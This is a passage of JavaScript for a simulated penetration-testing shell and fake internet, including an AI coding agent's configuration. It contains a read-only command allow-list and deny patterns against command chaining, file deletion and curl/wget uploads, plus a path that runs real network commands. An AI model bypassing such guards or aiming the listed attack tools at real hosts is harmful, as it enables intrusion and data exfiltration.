    if (arg === 'off' || arg === 'down' || arg === 'disconnect') { t.vpnOff(); return 'vpn: off · this PC answers as ' + t.homeIp() + ' again.'; }
    if (arg === 'list' || arg === 'providers' || arg === 'ls') {
      const cur = t.vpn.provider.id;
      return ['FAKE VPN PROVIDERS · none of them exist', ''].concat(t.providers().map(p =>
        '  ' + (p.id === cur ? '*' : ' ') + ' ' + (p.name + '               ').slice(0, 16) + p.cc + '   ' + p.tag)).join('\n') +
        '\n\n  vpn connect <provider|country code>   ·   vpn off';
    }
    const v = t.vpn;
    return [
      'VPN · ' + (v.on ? 'on' : 'off'),
      '',
      v.on ? '  provider: ' + v.provider.name + ' (' + v.provider.tag + ')' : '  no tunnel: the moundshell, the Browser and every simulated site see ' + t.homeIp(),
      v.on ? '  exit: ' + v.city + ' (' + v.cc + ') · ' + v.ip : '',
      '  what the PC sees: ' + t.publicIp() + (t.on ? '  ·  Tor is also on, so the VPN only wraps the circuit' : ''),
      '',
      '  countries: ' + t.countries().join(' '),
      '  vpn on [cc] | off | list | connect <provider|cc>'
    ].filter(x => x !== '').join('\n');
  }

  /* Real network commands, answered by this PC when internet access is switched on in Settings. The fake internet is
     never mixed in: a command aimed at a fake website, a fake PC, the dark web or an Open Range host stays simulated,
     and so does everything while a breach is running. Whole PC mode already runs the real commands itself. */
  const REAL_NET_HEAD = /^(?:ipconfig|ip|ifconfig|iwconfig|route|arp|netstat|getmac|netsh|ping|ping6|tracert|traceroute|tracepath|nslookup|dig|host|curl|wget)$/i;
  let realNetHosts = null;
  function realNetHostsSet() {
    if (realNetHosts) return realNetHosts;
    realNetHosts = new Set();
    try {
      const web = (A && A.cyberWeb) || null;
      (web && web.all ? web.all() : []).forEach(s => { if (s && s.host) realNetHosts.add(String(s.host).toLowerCase()); });
      (web && web.dark ? web.dark() : []).forEach(s => { if (s && s.host) realNetHosts.add(String(s.host).toLowerCase()); });
      (web && web.mailHosts ? web.mailHosts() : []).forEach(h => realNetHosts.add(String(h).toLowerCase()));
    } catch (e) { }
    return realNetHosts;
  }
  /* does this line name anything inside the fake internet? */
  function namesFakeHost(line) {
    const text = String(line || '');
    try { if (A.cyberWeb && A.cyberWeb.isDarkHost && A.cyberWeb.isDarkHost(text)) return true; } catch (e) { }
    const hosts = text.match(/\b(?:[a-z0-9][a-z0-9-]*\.)+[a-z]{2,24}\b/gi) || [];
    if (!hosts.length) return false;
    const known = realNetHostsSet();
    return hosts.some(h => {
      const host = String(h).toLowerCase().replace(/\.$/, '');
      if (/\.(?:onion|example|internal|lab|local|test|invalid)$/.test(host)) return true;
      if (/(?:^|\.)(?:moundshroud|moundhub|hiddenwiki|flagbazaar)\.[a-z]/.test(host)) return true;
      return known.has(host);
    });
  }
  async function realNetOverride(line) {
    const bare = String(line || '').trim();
    if (!bare || scopeMode !== 'app' || breach) return null;
    /* the server holds the internet switch: it answers "off" and the simulated answer is used instead, so this is
       right even when the Settings page has just been toggled and the page has not refreshed its copy yet */
    const head = bare.split(/\s+/)[0].toLowerCase();
    if (!REAL_NET_HEAD.test(head)) return null;
    if (namesFakeHost(bare)) return null;
    try {
      const r = await fetch('/api/net/real', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ line: bare }) });
      if (!r.ok) return null;
      const d = await r.json();
      if (!d || d.ok !== true || typeof d.output !== 'string') return null;
      return d.output;
    } catch (e) { return null; }
  }

  /* Lines the shell answers differently depending on the network mode: the same commands the player already types. */
  function netOverride(line) {
    const bare = String(line || '').trim();
    if (!bare || !A.tor) return null;
    const t = A.tor;
    /* the combined shell keeps its own `ipconfig`: the Windows command reports the machine, and the tunnel is still
       visible with `ip a` */
    const keepWindowsIpconfig = shellFamily() === 'all';
    if (/^(?:ip\s+(?:a|addr|address|route)|ifconfig|iwconfig)\s*$/.test(bare) ||
      (!keepWindowsIpconfig && (t.on || (t.vpn && t.vpn.on)) && /^(?:ipconfig(?:\s+\/all)?|get-netipaddress|get-netipconfiguration)\s*$/i.test(bare))) {
      const v = t.vpn;
      const out = ['1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536', '    inet 127.0.0.1/8 scope host lo',
        '2: eth0: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500', '    inet ' + t.homeIp() + '/24 brd ' + t.homeIp().replace(/\.\d+$/, '.255') + ' scope global eth0'];
      if (v.on) out.push('3: tun0: <POINTOPOINT,MULTICAST,NOARP,UP,LOWER_UP> mtu 1420', '    inet 10.8.0.6/24 scope global tun0', '    vpn exit ' + v.ip + ' (' + v.city + ', ' + v.cc + ') via ' + v.provider.name);
      if (t.on) out.push('4: socks5 127.0.0.1:9050 (tor) · circuit ' + t.hops().map(h => h.ip).join(' → '));
      return out.join('\n');
    }
    if (/^(?:curl|wget|invoke-webrequest|iwr|invoke-restmethod|irm)\s+(?:-\w+\s+)*(?:https?:\/\/)?(?:ifconfig\.me|ipinfo\.io|ip\.me|icanhazip\.com|myip\.online)(?:\/\S*)?\s*$/i.test(bare)) return t.publicIp();
    /* an onion only resolves inside a circuit, exactly as on a real machine */
    if (netOnionOf(bare)) {
      if (!t.on && /^(?:tor|vpn)\b/i.test(bare) === false) return 'resolve: .onion: no route to host (no Tor circuit — run `tor on` first)';
      const m = /\b([a-z2-7]{16,56}\.onion)\b/i.exec(bare);
      if (m && A.cyberWeb && A.cyberWeb.serve) {
        const hit = A.cyberWeb.locate ? A.cyberWeb.locate('https://' + m[1] + '/') : null;
        if (hit && hit.site) {
          const res = A.cyberWeb.serve(hit.site, '/', 'GET');
          if (/^(?:curl)\b/i.test(bare) && !/\s-(?:o|O)\s/.test(bare)) return String(res.body || '').slice(0, 20000);
          if (/^(?:wget)\b/i.test(bare)) return 'Saving to: \u2018index.html\u2019\n\u2018index.html\u2019 saved [' + String(res.body || '').length + '] · through ' + t.exitIp() + ' (' + t.exitCc() + ')';
        }
      }
    }
    return null;
  }

  /* ---- difficulty: how hard a site is to work, read from what the site is ---------------------------------------------- */
  function difficultyCommand(rest) {
    const arg = String(rest == null ? '' : rest).trim();
    const dark = (A && A.cyberDark) || null;
    if (!dark || !dark.difficulty) return 'difficulty: the fake internet is not loaded in this page.';
    const stars = n => '★★★★★'.slice(0, n) + '☆☆☆☆☆'.slice(0, Math.max(0, 5 - n));
    const row = s => {
      const d = dark.difficulty(s);
      return '  ' + stars(d.stars) + '  ' + String(d.score).padStart(3) + '/100  ' + (d.level + '        ').slice(0, 10) + '  ' + (String(s.brand || s.host).slice(0, 30) + '                              ').slice(0, 32) + ' ' + s.host;
    };
    const table = (list, title) => {
      const sorted = list.slice().sort((a, b) => dark.difficulty(b).score - dark.difficulty(a).score);
      return title + ' · ' + sorted.length + ' sites, hardest first\n\n' + sorted.slice(0, 40).map(row).join('\n') +
        (sorted.length > 40 ? '\n  … and ' + (sorted.length - 40) + ' more (difficulty <host> asks about one)' : '');
    };
    if (/^(?:dark|onion|onions)$/i.test(arg)) return table(dark.sites().filter(s => s.dark), 'ONION DIFFICULTY');
    if (/^(?:gov|government|agencies|police)$/i.test(arg)) return table(dark.agencies(), 'GOVERNMENT & POLICE PORTALS');
    if (/^(?:all|list|everything)$/i.test(arg)) {
      const { CW } = fakeWorld();
      let surface = []; try { surface = CW && CW.all ? CW.all().filter(s => !s.dark) : []; } catch (e) { }
      return table(surface.concat(dark.sites()), 'EVERY SITE IN THE FAKE INTERNET');
    }
    /* one site: the open tab, a host, an address, or a name from the index */
    const { CW } = fakeWorld();
    let site = null, at = null;
    if (!arg || /^(?:current|here|this|page)$/i.test(arg)) {
      const cur = currentBrowserUrl();
      at = cur ? fakePick(CW, cur, { create: false }) : null;
      site = at && at.site;
      if (!site) return 'difficulty: nothing is open in the Browser. Try `difficulty dark`, or name a site: difficulty cai-intel.onion';
    } else {
      const clean = arg.replace(/^https?:\/\//, '').replace(/\/.*$/, '');
      site = dark.find(clean)
        || (dark.search(arg)[0] || null)
        || ((at = fakePick(CW, arg, { create: false })) && at.site)
        || null;
    }
    if (!site) return 'difficulty: no site called “' + arg + '”. `difficulty dark` lists the onions, `difficulty all` lists everything.';
    const d = dark.difficulty(site);
    const routes = (() => { try { return dark.scan(site).length; } catch (e) { return '?'; } })();
    const portals = d.gov ? '\n  family: one of ' + dark.agencies().length + ' government portals in the index' : '';
    const start = d.gov ? 'A wall, by design. Read it first: `paths`, then `breach current` to see what the range says about a portal. The report form and the press page are the only things it accepts.'
      : site.leaks ? 'Start with the catalogue: `browser read current` on an archive page, then `paths` for /leaks/<id>/files. The interesting rows are the ones with the oldest provenance.'
        : site.market ? 'Start with `paths` and `leaked current`; an escrow market leaks its own user table, and those IPs answer in this shell.'
          : 'Start with `paths`, then `breach current` for the simulated range, and `leaked current` if the site keeps accounts.';
    return 'DIFFICULTY · ' + String(d.brand) + '\n' +
      '  https://' + site.host + '/  ·  ' + d.kind + (site.dark ? ' · onion' : ' · clearnet') + portals + '\n' +
      '  ' + stars(d.stars) + '  ' + d.score + '/100  ·  ' + d.level.toUpperCase() + '\n\n' +
      '  Why ' + d.score + ':\n' + d.why.map(w => '    · ' + w).join('\n') + '\n\n' +
      '  Content: ' + routes + ' routes on a directory scan · ' + (Array.isArray(site.users) ? site.users.length : 0) + ' rows in its user table · ' +
      (site.leaks ? 'a leak catalogue' : site.market ? 'a cart and an escrow balance' : 'no storefront') + '\n' +
      '  Where to start: ' + start + '\n\n' +
      '  harder: difficulty dark   ·   every portal: difficulty gov   ·   everything: difficulty all';
  }

  function commandBrief() {
    if (room && commandCache.room === room) return commandCache.text;
    const names = new Set();
    const add = name => { if (typeof name === 'string' && /^[a-z][a-z0-9_.+-]{0,23}$/i.test(name)) names.add(name); };
    try { Object.keys((room && room.cmds) || {}).forEach(add); } catch (e) { }
    try { moundshellCommands().forEach(entry => add(String(entry.name || '').trim().split(/\s+/)[0])); } catch (e) { }
    ['targets', 'leaked', 'ssh', 'paths', 'breach', 'browser', 'virus', 'solve', 'range', 'guide', 'pentest', 'current', 'tor', 'vpn', 'difficulty', 'help']
      .forEach(add);
    const text = [...names].sort().join(' · ');
    if (room) commandCache = { room, text };
    return text;
  }
  /* ---- /chat's read-only hands ----------------------------------------------------------------------------------------- */
  /* /chat is the answer-only side of mcode, but it still has to be able to look: a question about a file, a range or a
     website is answered from this terminal, not from the model's memory. So it may run commands from this list, and only
     these. Nothing here writes, builds, installs, deletes, starts a service or leaves the page — a read command that can
     be talked into a write (find -delete, sort -o, curl -o, git commit) is caught by the flag checks below. */
  const READ_COMMANDS = new Set([
    'ls', 'dir', 'pwd', 'cat', 'head', 'tail', 'wc', 'grep', 'egrep', 'fgrep', 'find', 'file', 'stat', 'du', 'df', 'tree',
    'sort', 'uniq', 'cut', 'tr', 'diff', 'cmp', 'echo', 'which', 'whereis', 'type', 'whoami', 'id', 'uname', 'hostname',
    'date', 'uptime', 'ps', 'env', 'printenv', 'history', 'realpath', 'basename', 'dirname', 'readlink',
    'md5sum', 'sha1sum', 'sha256sum', 'base64', 'rev', 'nl', 'less', 'more', 'help', 'alias', 'man', 'ip', 'ss',
    'ifconfig', 'netstat', 'git',
    'targets', 'current', 'browser', 'leaked', 'userdump', 'siteusers', 'paths', 'status', 'loot', 'hint', 'guide',
    'nmap', 'whatweb', 'gobuster', 'nikto', 'curl', 'wget', 'dig', 'nslookup', 'host', 'whois', 'ping', 'traceroute'
  ]);
  /* shell syntax that can turn a read into a write or a second command */
  const WRITE_SYNTAX = /[<>]|`|\$\(|\$\[|\$\{|;|&&|\|\||\r|\n/;
  /* Why this line may not run in /chat, or '' when it may. One reason only: what it was about to do that is not reading. */
  function readOnlyProblem(line) {
    const text = String(line == null ? '' : line).replace(/\r?\n/g, ' ').trim();
    if (!text) return 'it is empty';
    if (WRITE_SYNTAX.test(text)) return 'it redirects, substitutes or chains commands, and /chat only reads';
    for (const piece of text.split('|')) {
      const words = piece.trim().split(/\s+/).filter(Boolean);
      if (!words.length) return 'it has an empty pipe';
      const cmd = words[0].toLowerCase();
      if (!READ_COMMANDS.has(cmd)) return '`' + cmd + '` is not a read-only command in /chat';
      const rest = words.slice(1).join(' ');
      if (cmd === 'find' && /(?:^|\s)-(?:delete|exec|execdir|ok|okdir|fprint|fprintf|fls)\b/.test(rest)) return 'find may not delete files or run another command';
      if (cmd === 'sort' && /(?:^|\s)-o\b/.test(rest)) return 'sort may not write a file';
      if (cmd === 'tree' && /(?:^|\s)-o\b/.test(rest)) return 'tree may not write a file';
      if (/^(?:curl|wget)$/.test(cmd) && /(?:^|\s)(?:-o\b|-O\b|--output\b|-d\b|--data\b|-X\b|--request\b|-T\b|--upload-file\b|-F\b|--form\b|--post-data\b)/.test(rest)) return 'curl and wget may only fetch a page to read, never save it or post to it';
      if (cmd === 'git') {
        const sub = (words[1] || '').toLowerCase();
        if (!['status', 'log', 'diff', 'show', 'branch', 'tag', 'remote', 'rev-parse', 'ls-files', 'blame', 'shortlog', 'describe'].includes(sub)) {
          return 'git in /chat is read-only: status, log, diff, show, branch, tag, remote, ls-files, blame';
        }
        if (['branch', 'tag'].includes(sub) && words.slice(2).some(w => /^-(?:d|D|c|C|m|M|f)\b/.test(w))) return 'git may not create, move or delete anything here';
      }
    }
    return '';
  }
  /* Runs one line for /chat, or answers with the reason it will not be run. */
  async function chatRead(command) {
    const why = readOnlyProblem(command);
    if (why) return { ok: false, text: 'Not run in /chat: ' + why + '. /chat only looks at things \u2014 use /code for work that changes something.' };
    try { return { ok: true, text: await mcodeShell(command) }; } catch (e) { return { ok: false, text: String(e && e.message || e) }; }
  }
  function buildMcode() {
    const TP = window.TerminalPlayground;
    if (!TP || !TP.mcode || !TP.mcode.create) return null;
    const modelFilter = m => m && !m.cloud && !/embed|(?:^|[-:])cloud$|^free-/i.test(m.name || '');
    try {
      return TP.mcode.create({
        unlocked: () => true,
        maxSteps: Infinity,
        /* /code works like the Agent tab's coding agent: a plain line is a normal message, and commands only start
           running once the player has pointed it at something. */
        assist: true,
        /* an open range or a leaked PC's shell is a session mcode may leave: `exit` is a normal command there */
        canLeave: () => !!(breach || pcSession),
        ai: () => service(),
        models: async signal => {
          if (A.ai && A.ai.models) return await A.ai.models(signal);
          const r = await fetch('/api/models', { signal });
          if (!r.ok) throw new Error('Models unavailable');
          const { models = [] } = await r.json();
          return models.filter(modelFilter).map(m => m.name).filter(Boolean);
        },
        catalog: async signal => {
          if (A.ai && A.ai.catalog) return await A.ai.catalog(signal);
          const r = await fetch('/api/models', { signal });
          if (!r.ok) throw new Error('Models unavailable');
          const { models = [], hardware = null } = await r.json();
          return { hardware, models: models.filter(m => modelFilter(m) && !/-agent(?:-\d+k)?(?::latest)?$|-\d+k-agent(?::latest)?$/i.test(m.name || '')) };
        },
        interp: A.interp ? (lang, code, signal) => A.interp.run(lang, code, { isolated: true, collectFigures: false, signal }).then(A.interp.asText) : null,
        swarmStore: {
          load: () => { try { return JSON.parse(localStorage.getItem('aeshell_mcode_swarm') || 'null'); } catch (e) { return null; } },
          save: value => { try { localStorage.setItem('aeshell_mcode_swarm', JSON.stringify(value)); } catch (e) { } }
        },
        /* the model chosen with /model is remembered across sessions and reloads, so /code never falls back to a
           default the user never chose */
        modelStore: {
          load: () => { try { return localStorage.getItem('aeshell_mcode_model') || ''; } catch (e) { return ''; } },
          save: name => { try { localStorage.setItem('aeshell_mcode_model', String(name || '')); } catch (e) { } }
        },
        whipCursor: A.mcodeWhip ? {
          on: onCrack => A.mcodeWhip.on({ onCrack, host: wrap, target: () => (mcode && mcode.open()) ? out : null }),
          off: () => A.mcodeWhip.off()
        } : null,
        context: () => {
          const isPc = scopeMode === 'pc';
          const shName = shellDisplayName();
          const rootLbl = isWinFamily() ? 'C:\\app' : '~/app';
          return {
            key: 'mound-shell', real: true,
            location: isPc
              ? 'Whole PC (' + shName + (pcCwd ? ' · ' + pcCwd : '') + ')'
              : 'Moundshroud app shell (' + shName + ', this app’s own files)',
            shellName: shName,
            chatHint: 'Ask about any ' + shName + ' command, or about any file in this app — I look it up in this shell and give you the path.',
            chat: isPc
              ? 'You are running inside MoundShell in Whole-PC mode using ' + shName + ' (cwd: ' + (pcCwd || 'user home') + ').\n' +
                'Commands run directly on the user’s computer in ' + shName + '. MoundShell’s own commands (app, browser, breach, targets, tor, vpn, virus, tools, help) also work here.'
              : 'The Moundshroud app source tree is mounted at ' + rootLbl + ', and this ' + shName + ' shell already starts inside it.\n' +
                'Use paths relative to ' + rootLbl + ': server.js, lib/, web/, web/js/, desktop/, tests/. Do NOT prefix them with app/ — there is no app/app folder.\n' +
                'You can run any ' + shName + ' command in this shell, and every app file is on the disk. ' +
                'This shell can only read and change files inside ' + rootLbl + ' (the app itself). Nothing outside it exists here unless the user switches to Whole-PC mode.\n' +
                'This shell also carries a simulated breach range, entirely in this page: `targets` lists the offline pages the Browser holds and the generated fake-internet sites; `breach <n>` or `breach web <n|host>` starts an engagement; inside it nmap, whatweb, gobuster, nikto, curl, sqlmap, shell, sudo -l, status, loot, hint, report and guide all work, and every ' + shName + ' command still works there too. Every host, account, file and flag is invented, no socket is opened, and nothing outside this app is reachable.',
            breach: true,
            /* every command this shell really answers to, handed to /code so it knows the whole inventory — and just a
               leaked PC's own commands while mcode is sitting in that machine's shell */
            commands: pcSession ? PC_COMMANDS + '  (this is ' + pcSession.pc.hostname + '\u2019s own shell: only these, and exit leaves it)' : commandBrief(),
            task: '',
            plan: isPc
              ? 'Ask a question, or /code <task> to let mcode work on your PC using ' + shName + '.'
              : 'Ask a question, or /code <task> to let mcode work on this app’s files or the simulated breach range in this ' + shName + ' shell.'
          };
        },
        /* What the shell can tell mcode before it plans. Inside a range the stage is handed over on every turn — the
           target, its floor, which objectives are ticked and what the terminal has already run — so mcode always knows
           where the breach stands. The range's exact next step is added only when the message points at the engagement:
           on every other line it turned a greeting into an order to start scanning. */
        shellState: request => {
          const out = [breach ? rangeBrief() : shellBrief()];
          if (breach && POINTS_AT_RANGE.test(String(request || ''))) {
            try { out.push(String(breach.run('hint'))); } catch (e) { }
          }
          return out.filter(Boolean).join('\n\n');
        },
        recent: () => sessionLog.slice(-40).map(line => line.t),
        /* the harness rewrites one line in place while an arrow-key list is open, so the newest line is handed back */
        write: text => { say(text); paint(); return lines[lines.length - 1]; },
        /* mcode gets the command's real output back, not a promise: that is why the harness used to sit silent here.
           It is the same shell the user types into, so a task can also start and work the simulated breach range. */
        shell: command => mcodeShell(command),
        /* /chat may look through this shell, read-only: the guard above refuses everything that would change anything */
        chatShell: command => chatRead(command),
        /* mcode's own lines change while a turn runs (an approval question, a menu): the prompt follows them, so the
           terminal says choose ↑ ↓ · Enter while it is waiting for the user. */
        refresh: () => { paint(); if (promptEl) promptEl.textContent = promptText(); },
        visible: () => !!mcode && mcode.open(),
        save: () => { try { localStorage.setItem('aeshell_mcode_seen', String(Date.now())); } catch (e) { } },
        /* /chat and /code ask before a command runs — the setting is in /help and remembered in this browser */
        confirm: true,
        /* the /help setting: ask before a command runs. Remembered in this browser, so the answer sticks across reloads. */
        settingsStore: {
          load: () => { try { return JSON.parse(localStorage.getItem('aeshell_mcode_confirm') || 'null'); } catch (e) { return null; } },
          save: value => { try { localStorage.setItem('aeshell_mcode_confirm', JSON.stringify(value)); } catch (e) { } }
        },
        sleep,
        /* /chat gets a read-only look at this app before it answers; /code already drives this same shell. */
        lookup: appLookup,
        instructions: CHAT_BRIEF,
        helpExtra: 'In this shell, /chat also searches the app\u2019s own files (read-only) before it answers and names the path it found, and it may run read-only commands here (ls, cat, grep, find, git status, nmap, status, hint \u2026) to answer from what the terminal really shows. Nothing runs until you say so: the command is shown in the terminal and you pick with \u2191 \u2193 \u2014 yes, no, or your own reply, which goes straight to the agent. /code asks the same way before every command. The first item under /help turns the questions off and on (/confirm off and /confirm on do the same), and the answer is remembered in this browser. It never writes, builds, installs, deletes or adds a file \u2014 /code is for that. /code is the agent here: a plain line is a normal message and it waits for you, so point it at the target or the file you are working on (\u201cwork the range\u201d, \u201cfix this file\u201d) and watch it start. /code can work the simulated breach range too: targets lists every target, breach <n> or breach web <n|host> starts one, and status, loot, report and guide all return text.',

      });
    } catch (e) { return null; }
  }

  /* ---- commands run straight against the in-memory app tree ------------------------------------------------- */
  /* mcode's harness calls this and needs the output as a string right away: returning a Promise left it empty-handed. */
  function runSync(raw) {
    const line = String(raw == null ? '' : raw);
    if (!room) return '';
    let output = '';
    const git = gitCommand(line);
    if (git !== null) {
      output = git;
    } else {
      /* the same commands, answered for the network mode the Browser is in: `ip a`, a public-IP lookup and an .onion */
      const net = netOverride(line);
      try { output = net != null ? net : room.run(line); } catch (e) { output = 'bash: ' + String(e && e.message || e); }
      const before = snapshot;
      snapshot = flat(room.snapshot().tree);
      try { persist(before, snapshot); } catch (e) { }
    }
    typed(promptText() + line);
    if (output) say(String(output).replace(/\n$/, ''));
    paint();
    if (promptEl) promptEl.textContent = promptText();
    return String(output == null ? '' : output);
  }
  /* mcode's /code drives this same shell, so a task may use every command the user can type here — including the
     breach range and the pages the Browser holds — and gets the text back. The range is invented inside this page and
     the libraries are local files, so none of it can reach the real computer. */
  async function mcodeShell(raw) {
    const line = String(raw == null ? '' : raw).trim();
    if (!line) return '';
    const first = line.split(/\s+/)[0].toLowerCase();
    const rest = line.slice(first.length).trim();
    const finish = text => {
      typed(promptText() + line);
      if (text) say(String(text).replace(/\n$/, ''));
      paint();
      if (promptEl) promptEl.textContent = promptText();
      return String(text == null ? '' : text);
    };
    try {
      /* inside a leaked PC every line is that machine's own shell, exactly as when the player is sitting in it */
      if (pcSession) {
        const out = pcSession.run(line);
        if (out === null) {
          const pc = pcSession.pc;
          pcSession = null;
          return finish('Connection to ' + pc.ip + ' (' + pc.hostname + ') closed. Back in bash.');
        }
        return finish(out || '');
      }
      /* ssh's password prompt: the next line mcode runs is the password, exactly as a player types it */
      if (pcAuth) {
        const attempt = line.trim();
        if (/^(?:exit|logout|cancel|abort)$/i.test(attempt)) { pcAuth = null; return finish('ssh: authentication cancelled.'); }
        const check = A.cyberPcs.login(pcAuth.pc, pcAuth.user, attempt);
        const pc = pcAuth.pc;
        pcAuth = null;
        return finish(check.ok ? pcOpen(pc, check.user) : check.why);
      }
      /* guide is the shell's own walkthrough, not a range command, so it is answered before the range: with a target
         open, `guide` used to fall through to the range's bash and answer "command not found" although the breach
         banner told the player to type it. The interactive shell already checks it in this order. */
      if (['guide', 'walkthrough', 'walk', 'tutorial'].includes(first)) return finish(await guideCommand(rest));
      /* inside the range every line is a range command, exactly as when the user types it. `exit` really leaves:
         the webshell first, then the range, so a task can move on to the next target instead of being trapped here. */
      if (breach) {
        if (/^(?:exit|logout)$/i.test(line)) {
          const inside = !/^kali@pentest/.test(String(breach.prompt()));
          return finish(String(inside ? breach.run('exit') : await breachCommand('end')));
        }
        return finish(await breach.run(line));
      }
      /* the two commands that reach beyond the app's own disk, answered exactly as the player's line is */
      if (['leaked', 'userdump', 'siteusers'].includes(first) && typeof A !== 'undefined' && A.cyberPcs) return finish(leakedFor(rest).text);
      if (['ssh', 'remote'].includes(first) && typeof A !== 'undefined' && A.cyberPcs) {
        const res = sshFor(rest);
        if (res) return finish(res.text);
      }
      if (first === 'breach') return finish(await breachCommand(rest));
      if (first === 'browser') return finish(await browserCommand(rest));
      if (['tor', 'vpn'].includes(first)) return finish(netCommand(line));
      if (first === 'difficulty') return finish(difficultyCommand(rest));
      if (['paths', 'wordlist', 'try'].includes(first)) return finish(pathsCommand(rest));
      if (first === 'targets') return finish(await targetsCommand(rest));
      if (['virus', 'antivirus', 'av', 'malware'].includes(first)) return finish(virusCommand(rest));
      if (['app', 'moundshroud', 'shroud'].includes(first)) return finish(await appCommand(rest));
      if (['juice', 'juiceshop'].includes(first)) return finish(await juiceCommand(rest));
      if (['tool', 'tools', 'toolkit'].includes(first)) return finish(await toolsCommand(rest));
      if (['secrets', 'strings', 'hashdir', 'checksums'].includes(first)) return finish(await toolsCommand(first === 'checksums' ? 'hashdir ' + rest : first + ' ' + rest));
      if (['rg', 'fd', 'jq', 'sd'].includes(first)) return finish(await microCommand(first, rest));
      if (['solve', 'submit', 'flag', 'flags'].includes(first)) return finish(await solveCommand(rest));
      if (first === 'range') return finish(rangeCommand(rest));
      if (scopeMode === 'pc') return finish(await runPcCommand(line));
    } catch (e) { return finish('shell: ' + String(e && e.message || e)); }
    return runSync(line);
  }
  /* `targets` — everything a breach or recon command may be pointed at, including every fake & trapped-virus website. */
  async function targetsCommand(rest) {
    const filter = String(rest == null ? '' : rest).trim().toLowerCase();
    const onlyVirus = /^(?:virus|trapped|malware)$/.test(filter);
    if (onlyVirus) return TRAP_SCAN_HINT;
    const showAll = filter === 'all';
    const out = ['BREACH & RECON TARGETS · every website in the Cyber Desktop browser (all simulated inside this page)', ''];
    const curUrl = currentBrowserUrl();
    const { CW, sites: fakeAll } = fakeWorld();
    if (curUrl) {
      const curAt = fakePick(CW, curUrl, { create: false });
      out.push('  CURRENTLY OPEN IN BROWSER — use `current` with any command:',
        '    ' + curUrl + (curAt && curAt.site ? '  (' + curAt.site.brand + ' · ' + (curAt.site.ip || '127.0.0.1') + ')' : ''), '');
    }
    if (!onlyVirus) {
      try {
        const items = await browserItems();
        const mine = items.filter(item => item.kind === 'mine');
        const books = items.filter(item => item.kind === 'book');
        out.push('  OFFLINE PAGES the Browser holds — start one with: breach <n>');
        if (mine.length) for (const item of mine) out.push('    ' + String(item.n).padStart(2) + '. ' + item.title + (item.url ? '  ·  ' + item.url : ''));
        else out.push('    none imported yet — import a page in the Browser, or use any website below');
        if (books.length) out.push('    + ' + books.length + ' bundled reference libraries (type `browser` to list)');
        out.push('');
      } catch (e) { out.push('  (the Browser libraries could not be listed: ' + String(e && e.message || e) + ')', ''); }
      out.push('  BUILT-IN BROWSER WEBSITES',
        '    moundhub.com               127.0.0.1    MoundHub (your repositories — not a scan target)',
        '    search.moundshroud.example 10.14.0.1    Moundshroud Search (fake internet index)',
        '    range.moundshroud.lab      10.66.0.1     Moundshroud Open Range (endless practice PCs · `range`)', '');
    }
    let fake = fakeAll;
    if (onlyVirus) fake = fake.filter(s => s.trapped);
    else if (filter && !showAll && CW && CW.search) fake = CW.search(filter, 80);
    const sanctuaries = fake.filter(isChurchSite);
    fake = fake.filter(s => !isChurchSite(s));
    out.push('  FAKE INTERNET websites (' + fake.length + ' matched · ' + fakeAll.length + ' total) — `breach <host>`');
    const limit = showAll ? 120 : 40;
    if (fake.length) {
      fake.slice(0, limit).forEach(site => out.push('    ' + String(site.id).padStart(3) + '. ' + site.host.padEnd(28) + ' ' + (site.ip || '').padEnd(13) + ' ' + (site.brand || site.host)));
      if (fake.length > limit) out.push('    …and ' + (fake.length - limit) + ' more (`targets <keyword>`, `targets virus`, or pass any domain directly)');
    } else if (!sanctuaries.length) out.push('    (no sites matched that filter — any domain you type is created automatically)');
    if (sanctuaries.length) out.push('    · ' + sanctuaries.length + ' church website' + (sanctuaries.length === 1 ? '' : 's') +
      ' in this list ' + (sanctuaries.length === 1 ? 'is' : 'are') + ' off limits to every tool in this shell — browse ' +
      (sanctuaries.length === 1 ? 'it' : 'them') + ' in the Cyber Desktop browser instead');
    out.push('', '  Every moundshell command works on every site above:',
      '    curl · wget · ping · dig · nslookup · host · whois · traceroute · nmap · masscan · whatweb · nikto · gobuster · ffuf · dirb · sqlmap · hydra · wpscan · openssl · nc · ssh',
      '    browser read|source|open|breach <site> · paths <site> · tool <name> <site> · virus scan|list|clean · breach <site> · guide <site>');
    return out.join('\n');
  }
  /* The help window's playground works on a throwaway copy of the app tree. It can list, read and search, but it can
     never write to the real shell (or the overlay the shell keeps in this browser): nothing typed in help can change
     the app. The copy is remade every time the help window opens, the way the sandboxes' help playground is fresh. */
  let manualRoom = null;
  function buildManualRoom() {
    manualRoom = null;
    if (!room || !window.TerminalPuzzles || !window.TerminalPuzzles.buildCustomFileRoom) return;
    try {
      const rShell = roomShellId();
      const current = flat(room.snapshot().tree), files = {};
      for (const [rel, text] of Object.entries(current.files)) files[rel] = text;
      manualRoom = window.TerminalPuzzles.buildCustomFileRoom({ shell: rShell, files, title: 'Help playground (copy)', brief: '', difficulty: 'insane', machine: machineInfo(), history: () => hist.slice() });
      manualRoom.run('cd app');
      if (!inAppCwdFor(manualRoom)) manualRoom.run(isWinFamily() ? 'cd C:\\app' : 'cd /app');
      wireBrowserCommands(manualRoom);
    } catch (e) { manualRoom = null; }
  }
  function runHelp(raw) {
    if (!manualRoom) return 'The help playground is not ready yet — close this window and open Help again.';
    let output = '';
    try { output = manualRoom.run(String(raw == null ? '' : raw)); } catch (e) { output = shellType + ': ' + String(e && e.message || e); }
    return String(output == null ? '' : output);
  }
  function helpPrompt() {
    let parts = [];
    try {
      const v = manualRoom && manualRoom.cwdPath ? manualRoom.cwdPath() : [];
      parts = (Array.isArray(v) ? v.slice() : String(v || '').replace(/^[A-Za-z]:/, '').replace(/\\/g, '/').split('/').filter(Boolean))
        .filter(p => p.toLowerCase() !== 'app');
    } catch (e) { parts = []; }
    const fam = shellFamily();
    if (fam === 'powershell') return 'PS C:\\app' + (parts.length ? '\\' + parts.join('\\') : '') + '> ';
    if (fam === 'cmd') return 'C:\\app' + (parts.length ? '\\' + parts.join('\\') : '') + '>';
    if (fam === 'zsh') return 'moundshroud@moundshroud ~/app' + (parts.length ? '/' + parts.join('/') : '') + ' % ';
    return 'moundshroud@moundshroud:~/app' + (parts.length ? '/' + parts.join('/') : '') + '$ ';
  }

  /* ---- the help window: the same Help Terminal the sandboxes use, with its playground and fullscreen ---------- */
  /* The moundshell's help is the Bash sandbox's help: the very same shell object, so every page, switch page,
     walkthrough and mission matches the Playground's Help window exactly. Only the playground underneath differs — it
     runs the copy of this app instead of the sandbox's pretend machine. */
